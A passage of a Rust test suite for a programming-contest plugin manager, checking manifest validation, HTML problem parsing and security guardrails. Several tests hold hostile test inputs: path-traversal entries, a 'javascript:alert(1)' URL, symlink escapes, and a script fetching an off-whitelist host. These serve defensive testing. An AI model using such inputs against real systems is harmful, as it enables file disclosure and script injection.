    big_toml.push_str(&"x".repeat(xcpc_domain::MAX_TRAINING_PACK_BYTES + 1024));
    std::fs::write(oversize_dir.join("trees/big.toml"), big_toml).unwrap();
    let oversize_check = crate::check_plugin_dir(&oversize_dir);
    assert!(!oversize_check.ok);
    assert!(
        oversize_check
            .issues
            .iter()
            .any(|i| i.message.contains("2 MiB")),
        "expected 2 MiB size limit error, got: {:?}",
        oversize_check.issues
    );

    // 9. Add one valid pack alongside the broken ones in data_dir: load_training_packs skips
    // broken packs with structured errors and still loads the valid pack cleanly.
    let good_dir = data_dir.join("plugins/good-pack");
    crate::init_plugin_scaffold(&good_dir, crate::ScaffoldKind::TrainingPack).unwrap();

    let loaded = pm.load_training_packs();
    assert_eq!(loaded.presets.len(), 1);
    assert_eq!(loaded.presets[0].plugin_id, "good-pack");
    assert!(
        loaded.errors.iter().any(|e| e.plugin_id == "cycle-pack"),
        "expected cycle-pack error in {:?}",
        loaded.errors
    );
    assert!(
        loaded.errors.iter().any(|e| e.plugin_id == "bad-icon-pack"),
        "expected bad-icon-pack error in {:?}",
        loaded.errors
    );
    assert!(
        loaded
            .errors
            .iter()
            .any(|e| e.plugin_id == "bad-metric-pack"),
        "expected bad-metric-pack error in {:?}",
        loaded.errors
    );
}

#[test]
fn phase8c_training_pack_accepts_extended_24_achievement_metrics() {
    let tmp = tempfile::tempdir().unwrap();
    let pack_dir = tmp.path().join("extended-metrics-pack");
    std::fs::create_dir_all(pack_dir.join("achievements")).unwrap();
    std::fs::write(
        pack_dir.join("manifest.toml"),
        r#"id = "extended-metrics-pack"
name = "Extended Metrics Pack"
version = "0.1.0"
capabilities = ["training_pack"]

[[achievement_packs]]
id = "ext"
name = "Extended Metrics"
entry = "achievements/ext.toml"
"#,
    )
    .unwrap();
    std::fs::write(
        pack_dir.join("achievements/ext.toml"),
        r#"[[achievements]]
id = "m1"
title = "Contest Rating"
icon = "trending-up"
kind = "tiered"
tiers = [1400, 1600, 1900, 2100]
[achievements.rule]
metric = "max_contest_rating"

[[achievements]]
id = "m2"
title = "Big Jump"
icon = "rocket"
kind = "highlight"
tiers = [100]
display_tier = 3
[achievements.rule]
metric = "max_rating_gain"

[[achievements]]
id = "m3"
title = "Win Streak"
icon = "flame"
kind = "tiered"
tiers = [3, 5, 8, 12]
[achievements.rule]
metric = "longest_rating_gain_streak"

[[achievements]]
id = "m4"
title = "In Contest"
icon = "swords"
kind = "highlight"
tiers = [1]
display_tier = 4
[achievements.rule]
metric = "in_contest_ac"
min_rating = 2000

[[achievements]]
id = "m5"
title = "All Domains Lit"
icon = "compass"
kind = "highlight"
tiers = [1]
display_tier = 4
[achievements.rule]
metric = "all_domains_lit"

[[achievements]]
id = "m6"
title = "Domain Proficient"
icon = "crown"
kind = "highlight"
tiers = [1]
display_tier = 4
[achievements.rule]
metric = "domain_fully_proficient"

[[achievements]]
id = "m7"
title = "Clean Streak"
icon = "check-circle"
kind = "tiered"
tiers = [5, 10, 20, 35]
[achievements.rule]
metric = "longest_clean_ac_streak"

[[achievements]]
id = "m8"
title = "Monthly Active"
icon = "calendar"
kind = "tiered"
tiers = [15, 22, 27, 30]
[achievements.rule]
metric = "max_monthly_active_days"

[[achievements]]
id = "m9"
title = "Sheet Items"
icon = "book-open"
kind = "tiered"
tiers = [10, 50, 150, 400]
[achievements.rule]
metric = "sheet_items_solved"

[[achievements]]
id = "m10"
title = "Sheet Sections"
icon = "layers"
kind = "tiered"
tiers = [1, 5, 20, 50]
[achievements.rule]
metric = "sheet_sections_completed"
include_optional = false

[[achievements]]
id = "m11"
title = "Sheets Clear"
icon = "trophy"
kind = "highlight"
tiers = [1]
display_tier = 4
[achievements.rule]
metric = "sheets_completed"
"#,
    )
    .unwrap();

    let check = crate::check_plugin_dir(&pack_dir);
    assert!(check.ok, "unexpected check issues: {:?}", check.issues);
}

#[test]
fn phase8c_problem_sheets_loading_sorting_warnings_and_security_guardrails() {
    let tmp = tempfile::tempdir().unwrap();
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);

    // 1. Pure problem_sheets training_pack plugin (no index.js, no trust gate, accepts `file` alias).
    let write_sheet_plugin =
        |plugin_id: &str, sheet_id: &str, skill_node: &str, use_file_alias: bool| {
            let dir = data_dir.join("plugins").join(plugin_id);
            std::fs::create_dir_all(dir.join("sheets")).unwrap();
            let entry_key = if use_file_alias { "file" } else { "entry" };
            std::fs::write(
                dir.join("manifest.toml"),
                format!(
                    r#"id = "{plugin_id}"
name = "Sheet Pack {plugin_id}"
version = "0.1.0"
capabilities = ["training_pack"]

[[problem_sheets]]
id = "{sheet_id}"
name = {{ zh = "题单 {sheet_id}", en = "Sheet {sheet_id}" }}
{entry_key} = "sheets/{sheet_id}.toml"
"#
                ),
            )
            .unwrap();
            std::fs::write(
                dir.join(format!("sheets/{sheet_id}.toml")),
                format!(
                    r#"id = "{sheet_id}"
name = {{ zh = "题单 {sheet_id}", en = "Sheet {sheet_id}" }}

[[sections]]
id = "sec-1"
name = {{ zh = "第一章", en = "Chapter 1" }}
skill_nodes = ["{skill_node}"]

  [[sections.items]]
  platform = "luogu"
  problem_key = "P1020"
  title = "导弹拦截"
  url = "https://www.luogu.com.cn/problem/P1020"
  required = true
"#
                ),
            )
            .unwrap();
            dir
        };

    let zeta_dir = write_sheet_plugin("zeta-sheets", "zeta-dp", "nonexistent-node-xyz", true);
    let alpha_dir = write_sheet_plugin("alpha-sheets", "alpha-dp", "dp-linear", false);

    // Unknown `skill_nodes` emits a non-fatal warning in check_plugin_dir and does NOT block pack.
    let zeta_check = crate::check_plugin_dir(&zeta_dir);
    assert!(
        zeta_check.ok,
        "unknown skill_nodes must not fail check: {:?}",
        zeta_check.issues
    );
    assert!(
        zeta_check
            .issues
            .iter()
            .any(|i| i.severity == "warning" && i.code == "UNKNOWN_SKILL_NODE"),
        "expected UNKNOWN_SKILL_NODE warning, got: {:?}",
        zeta_check.issues
    );

    // Pack and round-trip install `alpha-sheets`.
    let zip_path = tmp.path().join("alpha-sheets.zip");
    let pack = crate::pack_plugin_dir(&alpha_dir, Some(&zip_path)).unwrap();
    assert!(pack.files.contains(&"sheets/alpha-dp.toml".to_string()));

    let pm2 = PluginManager::new(tmp.path().join("data2"));
    let installed = pm2.install_from_zip(&zip_path).unwrap();
    assert!(!installed.pending_trust);
    let sheets2 = pm2.list_plugin_problem_sheets();
    assert_eq!(sheets2.len(), 1);
    assert_eq!(sheets2[0].0, "alpha-sheets");
    assert_eq!(sheets2[0].1.id, "alpha-dp");

    // Deterministic sorting by plugin_id across multiple plugins.
    let loaded = pm.load_training_packs();
    assert!(loaded.errors.is_empty(), "errors: {:?}", loaded.errors);
    assert_eq!(loaded.sheets.len(), 2);
    assert_eq!(loaded.sheets[0].plugin_id, "alpha-sheets");
    assert_eq!(loaded.sheets[1].plugin_id, "zeta-sheets");
    assert_eq!(loaded.warnings.len(), 1);
    assert_eq!(loaded.warnings[0].plugin_id, "zeta-sheets");

    // 2. Reject path traversal in [[problem_sheets]].
    let traversal_err = PluginManifest::from_toml_str(
        r#"id = "evil-sheet"
name = "Evil"
version = "0.1.0"
capabilities = ["training_pack"]

[[problem_sheets]]
id = "bad"
entry = "../escape.toml"
"#,
    )
    .unwrap_err();
    assert_eq!(traversal_err.code(), "INVALID_MANIFEST");

    // 3. Reject non-http(s) URL in problem sheet item.
    let bad_url_dir = tmp.path().join("bad-url-sheet");
    std::fs::create_dir_all(bad_url_dir.join("sheets")).unwrap();
    std::fs::write(
        bad_url_dir.join("manifest.toml"),
        r#"id = "bad-url-sheet"
name = "Bad URL"
version = "0.1.0"
capabilities = ["training_pack"]

[[problem_sheets]]
id = "bad-url"
entry = "sheets/bad-url.toml"
"#,
    )
    .unwrap();
    std::fs::write(
        bad_url_dir.join("sheets/bad-url.toml"),
        r#"id = "bad-url"
name = "Bad URL"

[[sections]]
id = "s1"
name = "S1"

  [[sections.items]]
  platform = "luogu"
  problem_key = "P1000"
  url = "javascript:alert(1)"
"#,
    )
    .unwrap();
    let bad_url_check = crate::check_plugin_dir(&bad_url_dir);
    assert!(!bad_url_check.ok);
}

#[test]
fn builtin_atcoder_and_codeforces_fetch_problem_parse_statements_and_samples() {
    let tmp = tempfile::TempDir::new().unwrap();
    let pm = PluginManager::new(tmp.path());

    // 1. AtCoder fetchProblem
    let atcoder_loaded = pm.load_plugin("atcoder").unwrap();
    let atcoder_html = r#"<!doctype html><html><body>
      <span class="h2">A - Past ABCs <a class="btn">Editorial</a></span>
      <div id="task-statement">
        <span class="lang-en">
          <div class="part"><section><h3>Problem Statement</h3><p>Given <var>S</var>, check if <var>1 \le N \le 349</var>.</p></section></div>
          <div class="part"><section><h3>Constraints</h3><ul><li><var>1 \le N \le 349</var></li></ul></section></div>
          <div class="part"><section><h3>Input</h3><p>Input is given from Standard Input:</p><pre><var>T</var>
<var>\mathrm{case}_1</var></pre></section></div>
          <div class="part"><section><h3>Output</h3><p>Print <code>Yes</code> or <code>No</code>.</p></section></div>
          <div class="part"><section><h3>Sample Input 1</h3><pre>ABC349</pre></section></div>
          <div class="part"><section><h3>Sample Output 1</h3><pre>Yes</pre><p>349 is valid.</p></section></div>
        </span>
      </div>
    </body></html>"#;
    let atcoder_http = Arc::new(MockHttpClient::new(move |req: &HttpRequest| {
        if req.url.contains("/contests/abc350/tasks/abc350_a") {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: atcoder_html.to_string(),
                body_base64: None,
            })
        } else if req.url.contains("problem-models.json") {
            ok_json(r#"{"abc350_a":{"difficulty":42.4}}"#)
        } else {
            Ok(HttpResponse {
                status: 404,
                headers: BTreeMap::new(),
                body: String::new(),
                body_base64: None,
            })
        }
    }));
    let at_ctx = HostContext {
        manifest: atcoder_loaded.info.manifest.clone(),
        http_client: atcoder_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(pm.kv_store("atcoder").unwrap()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let at_client = OjPluginClient::new(&atcoder_loaded.entry_source, &at_ctx);
    let at_detail = at_client
        .fetch_problem(
            &OjContext {
                handle: String::new(),
            },
            "abc350_a",
        )
        .unwrap()
        .expect("atcoder detail");
    assert_eq!(at_detail.title, "Past ABCs");
    assert_eq!(at_detail.raw_rating, Some(42.0));
    let at_md = at_detail.statement_md.as_deref().unwrap();
    assert!(at_md.contains("$S$"));
    assert!(at_md.contains("## Constraints"));
    assert!(at_md.contains("## Input"));
    assert!(at_md.contains("> $T$"));
    assert!(at_md.contains("> $\\mathrm{case}_1$"));
    assert!(!at_md.contains("```\nT\n"));
    assert!(at_md.contains("## Output"));
    assert!(at_md.contains("349 is valid."));
    assert_eq!(at_detail.samples.len(), 1);
    assert_eq!(at_detail.samples[0].input, "ABC349");
    assert_eq!(at_detail.samples[0].output, "Yes");

    // 2. Codeforces fetchProblem (including `<div class="test-example-line">` + `$$$` math)
    let cf_loaded = pm.load_plugin("codeforces").unwrap();
    let cf_html = r#"<!doctype html><html><body>
      <div class="problem-statement">
        <div class="header"><div class="title">A. Cover in Water</div></div>
        <div><p>Given <span class="tex-font-style-tt">s</span> of length $$$n$$$, compute $$$$$$a + b$$$$$$.</p><ul><li>Set $$$a_i := a_i \oplus a_{i+1}$$$$$$^{\text{*}}$$$.</li><li>Set $$$a_{i+1} := a_i \oplus a_{i+1}$$$.</li></ul><p>$$$^{\text{*}}$$$$$$\oplus$$$ denotes XOR.</p></div>
        <div class="input-specification"><div class="section-title">Input</div><p>First line has $$$t$$$.</p></div>
        <div class="output-specification"><div class="section-title">Output</div><p>Print the answer.</p></div>
        <div class="sample-tests">
          <div class="sample-test">
            <div class="input"><pre><div class="test-example-line test-example-line-even">2</div><div class="test-example-line test-example-line-odd">3</div><div class="test-example-line test-example-line-odd">...</div></pre></div>
            <div class="output"><pre>2
0</pre></div>
          </div>
        </div>
        <div class="note"><div class="section-title">Note</div><p>Example note.</p></div>
      </div>
      <span class="tag-box">greedy</span>
      <span class="tag-box">*800</span>
    </body></html>"#;
    let cf_http = Arc::new(MockHttpClient::new(move |req: &HttpRequest| {
        if req.url.contains("/problemset/problem/1900/A") {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: cf_html.to_string(),
                body_base64: None,
            })
        } else {
            // Simulate Cloudflare 403 on other problems -> graceful None
            Ok(HttpResponse {
                status: 403,
                headers: BTreeMap::new(),
                body: "Just a moment...".to_string(),
                body_base64: None,
            })
        }
    }));
    let cf_ctx = HostContext {
        manifest: cf_loaded.info.manifest.clone(),
        http_client: cf_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(pm.kv_store("codeforces").unwrap()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let cf_client = OjPluginClient::new(&cf_loaded.entry_source, &cf_ctx);
    let cf_detail = cf_client
        .fetch_problem(
            &OjContext {
                handle: String::new(),
            },
            "1900A",
        )
        .unwrap()
        .expect("cf detail");
    assert_eq!(cf_detail.title, "Cover in Water");
    assert_eq!(cf_detail.raw_rating, Some(800.0));
    assert_eq!(cf_detail.tags, vec!["greedy"]);
    let cf_md = cf_detail.statement_md.as_deref().unwrap();
    assert!(cf_md.contains("`s`"));
    assert!(cf_md.contains("$n$"));
    assert!(cf_md.contains("$$\na + b\n$$"));
    assert!(cf_md.contains("$a_i := a_i \\oplus a_{i+1}$ $^{\\text{*}}$."));
    assert!(cf_md.contains("$^{\\text{*}}$ $\\oplus$ denotes XOR."));
    assert!(!cf_md.contains("$$\n^{\\text{*}}"));
    assert!(cf_md.contains("## Input"));
    assert!(cf_md.contains("## Output"));
    assert!(cf_md.contains("## Notes"));
    assert_eq!(cf_detail.samples.len(), 1);
    assert_eq!(cf_detail.samples[0].input, "2\n3\n...");
    assert_eq!(cf_detail.samples[0].output, "2\n0");

    // 403 degrades gracefully to None
    let blocked = cf_client
        .fetch_problem(
            &OjContext {
                handle: String::new(),
            },
            "1900B",
        )
        .unwrap();
    assert!(blocked.is_none());
}

// ---- Phase 9A Stage B: `info_source` plugin capability tests ----

#[test]
fn info_source_pure_declarative_nav_packs_and_feeds_no_trust_required() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("xcpc-starter-info");
    std::fs::create_dir_all(plugin_dir.join("nav")).unwrap();
    std::fs::create_dir_all(plugin_dir.join("feeds")).unwrap();

    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "xcpc-starter-info"
name = "XCPC Starter Info"
version = "1.0.0"
capabilities = ["info_source"]

[[nav_packs]]
id = "core-nav"
name = { zh = "常用入口", en = "Essentials" }
entry = "nav/core.toml"

[[nav_packs]]
id = "tools-nav"
name = "Tools Nav"
entry = "nav/tools.json"

[[declarative_feeds]]
id = "qoj-news"
name = { zh = "QOJ 公告", en = "QOJ News" }
entry = "feeds/qoj.toml"

[[declarative_feeds]]
id = "local-json"
name = "Local JSON Feed"
entry = "feeds/local.json"
"#,
    )
    .unwrap();

    std::fs::write(
        plugin_dir.join("nav/core.toml"),
        r#"schema_version = 1
name = { zh = "核心导航", en = "Core Nav" }

[[categories]]
id = "oj"
name = { zh = "评测平台", en = "Online Judges" }
order = 10

[[entries]]
id = "codeforces"
category = "oj"
title = "Codeforces"
url = "https://codeforces.com"
description = { zh = "算法竞赛平台", en = "Competitive programming platform" }
tags = ["contest", "rating"]
"#,
    )
    .unwrap();

    std::fs::write(
        plugin_dir.join("nav/tools.json"),
        r#"{
  "schema_version": 1,
  "name": "Tools",
  "categories": [{ "id": "tools", "name": "Tools", "order": 20 }],
  "entries": [
    {
      "id": "oi-wiki",
      "category": "tools",
      "title": "OI Wiki",
      "url": "https://oi-wiki.org",
      "description": "Algorithm wiki",
      "tags": ["wiki"]
    }
  ]
}"#,
    )
    .unwrap();

    std::fs::write(
        plugin_dir.join("feeds/qoj.toml"),
        r#"schema_version = 1
id = "qoj-news"
name = { zh = "QOJ 首页公告", en = "QOJ Announcements" }
url = "https://qoj.ac/"
mode = "html"
ttl_seconds = 3600

[extract]
item_selector = "table.table tbody tr"
title = "td:nth-child(1) a"
url = "td:nth-child(1) a@href"
published_at = "td:nth-child(2)"
"#,
    )
    .unwrap();

    std::fs::write(
        plugin_dir.join("feeds/local.json"),
        r#"{
  "schema_version": 1,
  "url": "http://127.0.0.1:8080/news.json",
  "mode": "json",
  "extract": {
    "item_selector": "items",
    "title": "title",
    "url": "url"
  }
}"#,
    )
    .unwrap();

    let manifest = PluginManifest::from_file(&plugin_dir.join("manifest.toml")).unwrap();
    assert!(manifest.has_capability(PluginCapability::InfoSource));
    assert!(!manifest.requires_script_entry());
    assert!(!manifest.requires_trust());

    // Static check passes with zero JS.
    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(report.ok, "unexpected issues: {:?}", report.issues);

    // Packing includes nav_packs and declarative_feeds entries.
    let zip_path = tmp.path().join("out.zip");
    let pack = crate::pack_plugin_dir(&plugin_dir, Some(&zip_path)).unwrap();
    assert!(pack.files.contains(&"nav/core.toml".to_string()));
    assert!(pack.files.contains(&"nav/tools.json".to_string()));
    assert!(pack.files.contains(&"feeds/qoj.toml".to_string()));
    assert!(pack.files.contains(&"feeds/local.json".to_string()));

    // Linked via PluginManager: must NOT trigger pending_trust and loads cleanly.
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.link_plugin_dir(&plugin_dir).unwrap();
    assert!(!installed.pending_trust);
    assert!(installed.enabled);

    let loaded = pm.load_info_packs();
    assert!(loaded.errors.is_empty(), "errors: {:?}", loaded.errors);
    assert_eq!(loaded.nav_packs.len(), 2);
    assert_eq!(loaded.nav_packs[0].pack_id, "core-nav");
    assert_eq!(loaded.nav_packs[0].document.entries.len(), 1);
    assert_eq!(loaded.nav_packs[1].pack_id, "tools-nav");
    assert_eq!(loaded.nav_packs[1].document.entries[0].id, "oi-wiki");

    assert_eq!(loaded.declarative_feeds.len(), 2);
    assert_eq!(loaded.declarative_feeds[0].feed_id, "qoj-news");
    assert_eq!(
        loaded.declarative_feeds[0].descriptor.mode,
        crate::DeclarativeFeedMode::Html
    );
    assert_eq!(loaded.declarative_feeds[1].feed_id, "local-json");
    assert_eq!(
        loaded.declarative_feeds[1].descriptor.mode,
        crate::DeclarativeFeedMode::Json
    );
    assert_eq!(
        loaded.declarative_feeds[1].descriptor.id.as_deref(),
        Some("local-json")
    );
}

#[test]
fn info_source_manifest_validation_rules() {
    // Empty info_source (no nav_packs, declarative_feeds, info_feeds, or nav_dynamic)
    let err = PluginManifest::from_toml_str(
        r#"id = "empty-info"
name = "Empty Info"
version = "0.1.0"
capabilities = ["info_source"]
"#,
    )
    .unwrap_err();
    assert_eq!(err.code(), "INVALID_MANIFEST");

    // info_feeds requires script entry
    let m = PluginManifest::from_toml_str(
        r#"id = "dyn-feed"
name = "Dyn Feed"
version = "0.1.0"
capabilities = ["info_source"]

[[info_feeds]]
id = "news"
name = "News"
ttl_seconds = 600
"#,
    )
    .unwrap();
    assert!(m.requires_script_entry());

    // nav_dynamic = true requires script entry
    let m2 = PluginManifest::from_toml_str(
        r#"id = "dyn-nav"
name = "Dyn Nav"
version = "0.1.0"
capabilities = ["info_source"]
nav_dynamic = true
"#,
    )
    .unwrap();
    assert!(m2.requires_script_entry());

    // Invalid file extension for nav_packs
    let err = PluginManifest::from_toml_str(
        r#"id = "bad-ext"
name = "Bad Ext"
version = "0.1.0"
capabilities = ["info_source"]

[[nav_packs]]
id = "p"
name = "P"
entry = "nav/list.txt"
"#,
    )
    .unwrap_err();
    assert_eq!(err.code(), "INVALID_MANIFEST");

    // Path traversal in manifest entry
    let err = PluginManifest::from_toml_str(
        r#"id = "bad-path"
name = "Bad Path"
version = "0.1.0"
capabilities = ["info_source"]

[[declarative_feeds]]
id = "f"
name = "F"
entry = "../secret.toml"
"#,
    )
    .unwrap_err();
    assert_eq!(err.code(), "INVALID_MANIFEST");
}

#[test]
fn info_source_guardrails_path_traversal_symlink_size_and_urls() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("guardrail-plugin");
    std::fs::create_dir_all(plugin_dir.join("nav")).unwrap();
    std::fs::create_dir_all(plugin_dir.join("feeds")).unwrap();

    // Direct loader rejects path traversal
    let err = crate::load_nav_pack_file(&plugin_dir, "../escape.toml").unwrap_err();
    assert_eq!(err.code(), "ZIP_SLIP");
    let err = crate::load_declarative_feed_file(&plugin_dir, "../escape.json").unwrap_err();
    assert_eq!(err.code(), "ZIP_SLIP");

    // Symlink rejection (Unix)
    #[cfg(unix)]
    {
        let outside = tmp.path().join("outside.toml");
        std::fs::write(&outside, "schema_version = 1\n").unwrap();
        std::os::unix::fs::symlink(&outside, plugin_dir.join("nav/link.toml")).unwrap();
        let err = crate::load_nav_pack_file(&plugin_dir, "nav/link.toml").unwrap_err();
        assert_eq!(err.code(), "SYMLINK_ESCAPE");

        std::os::unix::fs::symlink(&outside, plugin_dir.join("feeds/link.toml")).unwrap();
        let err = crate::load_declarative_feed_file(&plugin_dir, "feeds/link.toml").unwrap_err();
        assert_eq!(err.code(), "SYMLINK_ESCAPE");
    }

    // Declarative feed > 256 KiB rejected
    let big_feed = format!(
        "schema_version = 1\nurl = \"https://example.com\"\nmode = \"html\"\n[extract]\nitem_selector = \"li\"\ntitle = \"a\"\nurl = \"a@href\"\n# {}\n",
        "x".repeat(crate::MAX_DECLARATIVE_FEED_BYTES + 64)
    );
    std::fs::write(plugin_dir.join("feeds/big.toml"), big_feed).unwrap();
    let err = crate::load_declarative_feed_file(&plugin_dir, "feeds/big.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Declarative feed non-HTTPS non-loopback rejected
    std::fs::write(
        plugin_dir.join("feeds/http.toml"),
        r#"schema_version = 1
url = "http://example.com/news"
mode = "html"
[extract]
item_selector = "li"
title = "a"
url = "a@href"
"#,
    )
    .unwrap();
    let err = crate::load_declarative_feed_file(&plugin_dir, "feeds/http.toml").unwrap_err();
    assert_eq!(err.code(), "HTTP_NOT_ALLOWED");

    // Declarative feed wrong schema_version rejected
    std::fs::write(
        plugin_dir.join("feeds/v2.toml"),
        r#"schema_version = 2
url = "https://example.com/news"
mode = "html"
[extract]
item_selector = "li"
title = "a"
url = "a@href"
"#,
    )
    .unwrap();
    let err = crate::load_declarative_feed_file(&plugin_dir, "feeds/v2.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Declarative feed invalid mode rejected
    std::fs::write(
        plugin_dir.join("feeds/badmode.toml"),
        r#"schema_version = 1
url = "https://example.com/news"
mode = "xml"
[extract]
item_selector = "li"
title = "a"
url = "a@href"
"#,
    )
    .unwrap();
    let err = crate::load_declarative_feed_file(&plugin_dir, "feeds/badmode.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Nav pack: non-http(s) URL rejected
    std::fs::write(
        plugin_dir.join("nav/badurl.toml"),
        r#"schema_version = 1
[[entries]]
id = "xss"
category = "oj"
title = "Evil"
url = "javascript:alert(1)"
"#,
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/badurl.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Nav pack: duplicate entry IDs rejected
    std::fs::write(
        plugin_dir.join("nav/dup.toml"),
        r#"schema_version = 1
[[entries]]
id = "same"
category = "oj"
title = "A"
url = "https://a.example.com"
[[entries]]
id = "same"
category = "oj"
title = "B"
url = "https://b.example.com"
"#,
    )
    .unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/dup.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Nav pack: > 64 categories rejected
    let mut too_many_cats = String::from("schema_version = 1\n");
    for i in 0..=crate::MAX_NAV_PACK_CATEGORIES {
        too_many_cats.push_str(&format!(
            "[[categories]]\nid = \"c{i}\"\nname = \"Cat {i}\"\n"
        ));
    }
    std::fs::write(plugin_dir.join("nav/cats.toml"), too_many_cats).unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/cats.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Nav pack: > 1000 entries rejected
    let mut too_many_entries = String::from("schema_version = 1\n");
    for i in 0..=crate::MAX_NAV_PACK_ENTRIES {
        too_many_entries.push_str(&format!(
            "[[entries]]\nid = \"e{i}\"\ncategory = \"oj\"\ntitle = \"E{i}\"\nurl = \"https://e.example.com/{i}\"\n"
        ));
    }
    std::fs::write(plugin_dir.join("nav/entries.toml"), too_many_entries).unwrap();
    let err = crate::load_nav_pack_file(&plugin_dir, "nav/entries.toml").unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Total nav_packs size > 2 MiB across two files rejected
    let half_plus = format!(
        "schema_version = 1\n# {}\n",
        "a".repeat(crate::MAX_NAV_PACKS_TOTAL_BYTES / 2 + 1024)
    );
    std::fs::write(plugin_dir.join("nav/part1.toml"), &half_plus).unwrap();
    std::fs::write(plugin_dir.join("nav/part2.toml"), &half_plus).unwrap();
    let big_manifest = PluginManifest::from_toml_str(
        r#"id = "big-nav"
name = "Big Nav"
version = "0.1.0"
capabilities = ["info_source"]

[[nav_packs]]
id = "p1"
name = "Part 1"
entry = "nav/part1.toml"

[[nav_packs]]
id = "p2"
name = "Part 2"
entry = "nav/part2.toml"
"#,
    )
    .unwrap();
    let err = crate::load_info_pack_from_dir(&plugin_dir, &big_manifest).unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
}

#[test]
fn info_source_quickjs_fetch_feed_nav_trust_gate_and_domain_whitelist() {
    let tmp = tempfile::TempDir::new().unwrap();
    let plugin_dir = tmp.path().join("icpc-news");
    std::fs::create_dir_all(&plugin_dir).unwrap();

    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "icpc-news"
name = "ICPC News"
version = "1.0.0"
entry = "index.js"
capabilities = ["info_source"]
nav_dynamic = true

[permissions]
domains = ["news.example.com"]

[[info_feeds]]
id = "announcements"
name = { zh = "赛事公告", en = "Announcements" }
ttl_seconds = 3600
"#,
    )
    .unwrap();

    std::fs::write(
        plugin_dir.join("index.js"),
        r#"function fetchInfoFeed(ctx) {
  if (ctx.feedId === "blocked") {
    host.http.fetch({ url: "https://evil.example.org/data.json" });
  }
  const res = host.http.fetch({
    url: "https://news.example.com/api/" + ctx.feedId + "?since=" + (ctx.since || 0),
  });
  const payload = JSON.parse(res.body);
  return {
    items: payload.items.map((it) => ({
      id: it.id,
      title: it.title,
      url: it.url,
      published_at: it.published_at,
      summary: it.summary,
      content: it.content,
      content_format: "markdown",
      tags: it.tags,
    })),
  };
}

function fetchInfoNav() {
  return {
    categories: [{ id: "official", name: { zh = "官网", en = "Official" }, order: 1 }],
    entries: [
      {
        id: "icpc",
        category: "official",
        title: "ICPC Global",
        url: "https://icpc.global",
        description: { zh: "ICPC 官网", en: "ICPC Homepage" },
        tags: ["icpc"],
      },
    ],
  };
}

module.exports = { fetchInfoFeed, fetchInfoNav };
"#
        .replace(
            "{ zh = \"官网\", en = \"Official\" }",
            "{ zh: \"官网\", en: \"Official\" }",
        ),
    )
    .unwrap();

    // check_plugin_dir succeeds when both exports exist.
    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(report.ok, "unexpected check issues: {:?}", report.issues);

    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.link_plugin_dir(&plugin_dir).unwrap();
    // Has domains permission -> MUST require trust!
    assert!(installed.pending_trust);

    let mock_http = Arc::new(MockHttpClient::new(|req| {
        assert!(
            req.url
                .starts_with("https://news.example.com/api/announcements?since=1700000000")
        );
        ok_json(
            r##"{
  "items": [
    {
      "id": "ann-1",
      "title": "ICPC Finals Schedule",
      "url": "https://news.example.com/finals",
      "published_at": 1700001234,
      "summary": "Schedule published",
      "content": "# Finals\nSee details.",
      "tags": ["icpc", "finals"]
    }
  ]
}"##,
        )
    }));
    let creds = Arc::new(MemoryCredentialStore::new());

    // Untrusted plugin is rejected by trust gate.
    let ctx = crate::InfoFeedFetchContext {
        feed_id: "announcements".to_string(),
        since: Some(1_700_000_000),
    };
    let err = pm
        .fetch_info_feed_with_host("icpc-news", &ctx, mock_http.clone(), creds.clone())
        .unwrap_err();
    assert_eq!(err.code(), "PLUGIN_UNTRUSTED");
    let err = pm
        .fetch_info_nav_with_host("icpc-news", mock_http.clone(), creds.clone())
        .unwrap_err();
    assert_eq!(err.code(), "PLUGIN_UNTRUSTED");

    // Trust the plugin and execute both hooks.
    pm.trust_plugin("icpc-news").unwrap();

    let feed_res = pm
        .fetch_info_feed_with_host("icpc-news", &ctx, mock_http.clone(), creds.clone())
        .unwrap();
    assert_eq!(feed_res.items.len(), 1);
    assert_eq!(feed_res.items[0].id, "ann-1");
    assert_eq!(feed_res.items[0].title, "ICPC Finals Schedule");
    assert_eq!(feed_res.items[0].published_at, Some(1_700_001_234));
    assert_eq!(
        feed_res.items[0].content_format.as_deref(),
        Some("markdown")
    );

    let nav_res = pm
        .fetch_info_nav_with_host("icpc-news", mock_http.clone(), creds.clone())
        .unwrap();
    assert_eq!(nav_res.categories.len(), 1);
    assert_eq!(nav_res.categories[0].id, "official");
    assert_eq!(nav_res.entries.len(), 1);
    assert_eq!(nav_res.entries[0].id, "icpc");

    // Domain whitelist enforced inside fetchInfoFeed.
    let blocked_ctx = crate::InfoFeedFetchContext {
        feed_id: "blocked".to_string(),
        since: None,
    };
    let err = pm
        .fetch_info_feed_with_host("icpc-news", &blocked_ctx, mock_http, creds)
        .unwrap_err();
    assert!(
        err.to_string().contains("DOMAIN_NOT_ALLOWED"),
